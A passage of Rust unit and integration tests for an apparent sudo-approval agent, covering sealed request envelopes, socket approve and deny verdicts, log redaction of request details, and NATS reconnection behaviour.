        assert_eq!(std::fs::read(&path).unwrap(), b"not a socket");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// A sealed request for this test's own identity, the way the hook seals
    /// one envelope per active device.
    #[cfg(feature = "unattended")]
    fn sealed_envelope_for(
        identity: &oshioki_agent::Identity,
        request: &oshioki_protocol::RequestV1,
    ) -> Vec<u8> {
        use oshioki_protocol::RequestEnvelopeV1;
        let raw = request.raw_json().unwrap();
        let sealed = oshioki_protocol::seal_v1(&raw, &identity.device_record("test")).unwrap();
        let envelope = RequestEnvelopeV1 {
            version: oshioki_protocol::VERSION_V1,
            request_id: request.request_id.clone(),
            host: request.host.clone(),
            user: request.user.clone(),
            issued_at: request.issued_at,
            expires_at: request.expires_at,
            sealed: vec![sealed],
        };
        envelope.validate().unwrap();
        serde_json::to_vec(&envelope).unwrap()
    }

    /// Drive `handle_socket` with one connected pair: frame in, verdict out.
    /// `Auto` needs the `unattended` feature, so this whole happy-path test
    /// only exists in the E2E build, like `run --auto` itself.
    #[cfg(feature = "unattended")]
    async fn socket_verdict(
        identity: std::sync::Arc<oshioki_agent::Identity>,
        approve: bool,
        envelope: &[u8],
    ) -> oshioki_protocol::DecisionV1 {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        let (mut hook_side, agent_side) = tokio::net::UnixStream::pair().unwrap();
        let serve = tokio::spawn(async move {
            let decider = super::Decider::Auto(approve);
            super::handle_socket(
                agent_side,
                &identity,
                &decider,
                super::RequestAdmission::new().reserve().unwrap(),
            )
            .await
        });
        let frame = oshioki_protocol::socket_v1::encode_frame(envelope).unwrap();
        hook_side.write_all(&frame).await.unwrap();
        let mut prefix = [0u8; oshioki_protocol::socket_v1::FRAME_LEN_BYTES];
        hook_side.read_exact(&mut prefix).await.unwrap();
        let len = usize::try_from(u32::from_be_bytes(prefix)).unwrap();
        let mut acknowledgement = vec![0u8; len];
        hook_side.read_exact(&mut acknowledgement).await.unwrap();
        let acknowledgement: oshioki_protocol::AliveV1 =
            serde_json::from_slice(&acknowledgement).unwrap();
        let request: oshioki_protocol::RequestEnvelopeV1 =
            serde_json::from_slice(envelope).unwrap();
        acknowledgement.validate(&request.request_id).unwrap();
        hook_side.read_exact(&mut prefix).await.unwrap();
        let len = usize::try_from(u32::from_be_bytes(prefix)).unwrap();
        let mut verdict = vec![0u8; len];
        hook_side.read_exact(&mut verdict).await.unwrap();
        serve.await.unwrap().unwrap();
        serde_json::from_slice(&verdict).unwrap()
    }

    /// The full local loop with an auto-approving agent: the sealed envelope
    /// comes back as a signed native approval for the same request.
    #[cfg(feature = "unattended")]
    #[tokio::test]
    async fn socket_auto_approve_returns_a_signed_verdict() {
        let dir = socket_test_dir("happy");
        let identity =
            oshioki_agent::Identity::from_material([0x41; 32], [0x42; 32], [0x43; 32]).unwrap();
        let mut request = request_for_reason();
        request.issued_at = now();
        request.expires_at = now() + 60;
        let envelope = sealed_envelope_for(&identity, &request);
        let identity = std::sync::Arc::new(identity);
        match socket_verdict(identity.clone(), true, &envelope).await {
            oshioki_protocol::DecisionV1::ApproveNative(approval) => {
                assert_eq!(approval.request_id, request.request_id);
                assert_eq!(approval.device_fingerprint, identity.fingerprint());
            }
            other => panic!("expected a native approval, got {other:?}"),
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Auto-deny travels the same path back as an explicit denial.
    #[cfg(feature = "unattended")]
    #[tokio::test]
    async fn socket_auto_deny_returns_a_denial() {
        let dir = socket_test_dir("deny");
        let identity =
            oshioki_agent::Identity::from_material([0x44; 32], [0x45; 32], [0x46; 32]).unwrap();
        let mut request = request_for_reason();
        request.issued_at = now();
        request.expires_at = now() + 60;
        let envelope = sealed_envelope_for(&identity, &request);
        let identity = std::sync::Arc::new(identity);
        match socket_verdict(identity.clone(), false, &envelope).await {
            oshioki_protocol::DecisionV1::Deny(denial) => {
                assert_eq!(denial.request_id, request.request_id);
                // Auto-deny signs like an explicit refusal: the hook
                // verifies this against the pinned record.
                oshioki_protocol::verify_deny_v1(&denial, &identity.device_record("laptop"))
                    .unwrap();
            }
            other => panic!("expected a denial, got {other:?}"),
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// The prompt renders the request to a live terminal only. Stdout backs
    /// the persistent agent log under launchd, so anywhere else the summary
    /// stays out and the opaque request id is all that is printed.
    #[test]
    fn prompt_hides_the_request_without_a_terminal() {
        let summary = "sudo on host: user runs /bin/secret --token abc\n  cwd: /tmp\n";
        let shown = prompt_output("req-1", summary, true);
        assert!(shown.contains(summary), "{shown}");
        let hidden = prompt_output("req-1", summary, false);
        assert!(hidden.contains("req-1"), "{hidden}");
        assert!(!hidden.contains("/bin/secret"), "{hidden}");
        assert!(!hidden.contains("--token abc"), "{hidden}");
    }

    /// Marker that request-shaped tracing tests hunt for. Plain ASCII so the
    /// terminal escaping passes it through visibly: if it reached the log,
    /// this test would see it.
    const LOG_PROBE: &str = "OQ-LOGPROBE-7f3a9c";

    /// A request carrying the marker in every field the log must never see:
    /// command, arguments, working directory, user, and process chain.
    fn request_for_log_probe() -> RequestV1 {
        RequestV1 {
            version: VERSION_V1,
            request_id: "req-logprobe-1".into(),
            nonce: encode_base64url(&[7; 16]),
            host: "host.example".into(),
            user: format!("user-{LOG_PROBE}"),
            uid: 1000,
            runas_uid: 0,
            execution: None,
            cwd: format!("/tmp/{LOG_PROBE}"),
            tty: None,
            command: format!("/tmp/{LOG_PROBE}/do"),
            argv: vec!["do".into(), format!("--token={LOG_PROBE}")],
            pid_chain: vec![format!("{LOG_PROBE}:4242")],
            env: vec![],
            session: None,
            reason: None,
            origin: None,
            supports_filter_deny: false,
            issued_at: now(),
            expires_at: now() + 60,
        }
    }

    /// Seal one envelope the way the hook seals one per active device.
    /// Unlike `sealed_envelope_for` this is not gated on `unattended`: seal
    /// and open work with a software key in every build.
    fn sealed_envelope_bytes(identity: &oshioki_agent::Identity, request: &RequestV1) -> Vec<u8> {
        let raw = request.raw_json().unwrap();
        let sealed = oshioki_protocol::seal_v1(&raw, &identity.device_record("test")).unwrap();
        let envelope = RequestEnvelopeV1 {
            version: VERSION_V1,
            request_id: request.request_id.clone(),
            host: request.host.clone(),
            user: request.user.clone(),
            issued_at: request.issued_at,
            expires_at: request.expires_at,
            sealed: vec![sealed],
        };
        envelope.validate().unwrap();
        serde_json::to_vec(&envelope).unwrap()
    }

    /// Tracing events captured into memory, so the test can prove request
    /// plaintext never reaches the log while the agent decides.
    #[derive(Clone, Default)]
    struct CapturedLogs(std::sync::Arc<std::sync::Mutex<Vec<u8>>>);

    impl CapturedLogs {
        fn text(&self) -> String {
            String::from_utf8_lossy(&self.0.lock().unwrap()).into_owned()
        }
    }

    struct CapturedGuard<'a>(std::sync::MutexGuard<'a, Vec<u8>>);

    impl std::io::Write for CapturedGuard<'_> {
        fn write(&mut self, bytes: &[u8]) -> std::io::Result<usize> {
            self.0.extend_from_slice(bytes);
            Ok(bytes.len())
        }

        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }

    impl<'a> tracing_subscriber::fmt::MakeWriter<'a> for CapturedLogs {
        type Writer = CapturedGuard<'a>;

        fn make_writer(&'a self) -> Self::Writer {
            CapturedGuard(self.0.lock().unwrap())
        }
    }

    /// A terminal prompter with a canned answer, so `decide` runs without a
    /// keyboard. The answer arrives after the prompt appears: lines already
    /// queued are stale input and `ask` discards them.
    fn canned_prompter(answer: &str) -> (Prompter, tokio::task::JoinHandle<mpsc::Sender<String>>) {
        let (sender, receiver) = mpsc::channel(8);
        let answer = answer.to_owned();
        let delivery = tokio::spawn(async move {
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
            sender.send(answer).await.unwrap();
            sender
        });
        (Prompter::new(receiver), delivery)
    }

    /// Decrypted request details must never enter the tracing log: no
    /// command, arguments, working directory, user, or process chain. The
    /// positive controls keep this honest — the probe proves the request
    /// really carried the marker, and the request ids in the log prove the
    /// capture really saw the decision paths.
    #[test]
    fn reconnect_backoff_is_bounded_on_both_ends() {
        use std::time::Duration;
        assert_eq!(super::reconnect_delay(0), Duration::from_secs(1));
        assert_eq!(super::reconnect_delay(7), Duration::from_secs(7));
        assert_eq!(super::reconnect_delay(10_000), Duration::from_secs(15));
    }

    /// After a reboot the VPN comes up a minute after the agent. The agent
    /// must not need a restart for that: connect returns at once, the
    /// subscription lands when the server does, and requests flow.
    #[tokio::test]
    async fn nats_subscription_survives_a_server_that_starts_late() {
        use futures::StreamExt as _;
        use std::process::{Command, Stdio};
        use std::time::Duration;
        let Ok(bin) = which_nats_server() else {
            eprintln!("nats-server not on PATH; skipping");
            return;
        };
        let port = {
            let probe = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
            probe.local_addr().unwrap().port()
        };
        let url = format!("nats://127.0.0.1:{port}");
        let started = std::time::Instant::now();
        let client = async_nats::ConnectOptions::new()
            .ignore_discovered_servers()
            .retry_on_initial_connect()
            .max_reconnects(None)
            .reconnect_delay_callback(super::reconnect_delay)
            .connect(&url)
            .await
            .expect("connect returns before the server exists");
        assert!(
            started.elapsed() < Duration::from_secs(5),
            "connect blocked on an absent server"
        );
        let mut requests = client.subscribe("oshioki.request.>").await.unwrap();

        let server = Command::new(bin)
            .args(["-a", "127.0.0.1", "-p", &port.to_string()])
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()
            .expect("spawn nats-server");
        let _server = KillOnDrop(server);

        // A fail-fast publisher that waits for the server, then keeps
        // publishing until the late subscription answers.
        let deadline = std::time::Instant::now() + Duration::from_secs(30);
        let publisher = loop {
            if let Ok(publisher) = async_nats::connect(&url).await {
                break publisher;
            }
            assert!(
                std::time::Instant::now() < deadline,
                "nats-server never came up"
            );
            tokio::time::sleep(Duration::from_millis(200)).await;
        };
        loop {
            publisher
                .publish("oshioki.request.test", "late".into())
                .await
                .unwrap();
            let _ = publisher.flush().await;
            match tokio::time::timeout(Duration::from_millis(300), requests.next()).await {
                Ok(Some(message)) => {
                    assert_eq!(message.payload.as_ref(), b"late");
                    break;
                }
                _ => assert!(
                    std::time::Instant::now() < deadline,
                    "subscription never took effect after the server started"
                ),
            }
        }
    }

    struct KillOnDrop(std::process::Child);
    impl Drop for KillOnDrop {
        fn drop(&mut self) {
            let _ = self.0.kill();
            let _ = self.0.wait();
        }
    }

    fn which_nats_server() -> Result<std::path::PathBuf, ()> {
        let path = std::env::var_os("PATH").ok_or(())?;
        std::env::split_paths(&path)
            .map(|dir| dir.join("nats-server"))
            .find(|candidate| candidate.is_file())
            .ok_or(())
    }

    /// The decision paths log the request ID and host for operability, but
    /// never the reason text (shown only on the Touch ID sheet or the
    /// terminal prompt) or any other request field.
    #[tokio::test]
    async fn request_plaintext_never_reaches_the_log() {
        let logs = CapturedLogs::default();
        let subscriber = tracing_subscriber::fmt()
            .with_max_level(tracing::Level::INFO)
            .with_ansi(false)
            .without_time()
            .with_writer(logs.clone())
            .finish();
        let _ = tracing::dispatcher::set_global_default(tracing::Dispatch::new(subscriber));

        let dir = socket_test_dir("logprobe");
        let store = MemoryStore::new();
        let identity = std::sync::Arc::new(
            oshioki_agent::Identity::generate_to_with(
                &dir.join("agent.json"),
                oshioki_agent::SignerKind::Software,
                &store,
            )
            .unwrap(),
        );

        // The probe request really carries the marker everywhere the log
        // must not see it. The Touch ID reason is shown on-device rather
        // than logged (asserted below via `text`), so it legitimately
        // carries the probe now that the sheet shows user/host/command.
        let request = request_for_log_probe();
        let reason = approval_reason(&request);
        assert!(
            reason.contains(&format!("user-{LOG_PROBE}")),
            "the reason should show who asked: {reason}"
        );

        // Terminal prompt path: answer yes to the canned prompt.
        let envelope: RequestEnvelopeV1 =
            serde_json::from_slice(&sealed_envelope_bytes(&identity, &request)).unwrap();
        let opened = identity.open_request(&envelope).unwrap().unwrap();
        let (prompter, _sender) = canned_prompter("y");
        let decision = decide(&identity, &Decider::Prompt(prompter), &opened, None)
            .await
            .unwrap();
        assert!(
            matches!(
                decision,
                LocalOutcome::Signed(oshioki_protocol::DecisionV1::ApproveNative(_))
            ),
            "the canned yes should approve"
        );

        // Local socket path: the same request through `handle_socket`, with a
        // Ledger that has lost its directory and has a fault to log.
        let ledger = ledger_lanes::recording_ledger(&dir);
        std::fs::remove_dir_all(dir.join("ledger")).unwrap();
        std::fs::write(dir.join("ledger"), "in the way").unwrap();
        let (mut hook_side, agent_side) = tokio::net::UnixStream::pair().unwrap();
        let frame =
            oshioki_protocol::socket_v1::encode_frame(&sealed_envelope_bytes(&identity, &request))
                .unwrap();
        hook_side.write_all(&frame).await.unwrap();
        let (prompter, _sender) = canned_prompter("y");
        let decider = Decider::Prompt(prompter);
        super::handle_socket(
            agent_side,
            &identity,
            &decider,
            RequestAdmission::with_recorder(ledger.recorder())
                .reserve()
                .unwrap(),
        )
        .await
        .unwrap();
        let mut prefix = [0u8; oshioki_protocol::socket_v1::FRAME_LEN_BYTES];
        hook_side.read_exact(&mut prefix).await.unwrap();
        let len = usize::try_from(u32::from_be_bytes(prefix)).unwrap();
        assert!(len > 0, "the socket path should answer");

        assert!(ledger.settle(std::time::Duration::from_secs(10)));
        assert_eq!(ledger.status().dropped, 2);

        let text = logs.text();
        assert!(text.contains("history fault"), "{text}");
        assert!(
            text.contains("req-logprobe-1"),
            "the capture missed the decision paths:\n{text}"
        );
        assert!(
            !text.contains(LOG_PROBE),
            "request plaintext reached the log:\n{text}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }
}
